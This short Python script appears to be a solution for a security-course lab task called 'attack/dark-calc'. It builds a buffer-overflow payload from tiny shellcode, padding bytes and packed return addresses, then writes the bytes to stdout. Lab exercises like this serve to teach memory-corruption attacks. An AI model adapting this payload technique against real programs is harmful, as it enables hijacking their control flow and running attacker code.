#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys
import struct

p64 = lambda x: struct.pack("<Q", x)

shellcode  = b"\xbf\x04\x00\x00\x00"   
shellcode += b"\xc3"                   

payload  = shellcode + b"A" * 10      
payload += b"B" * 8                    
payload += p64(0x721000800fd0)        
payload += p64(0x401a87)              
payload += b"\x1f\x1c\x40\x00\x00\x00\x00"  

sys.stdout.buffer.write(payload)
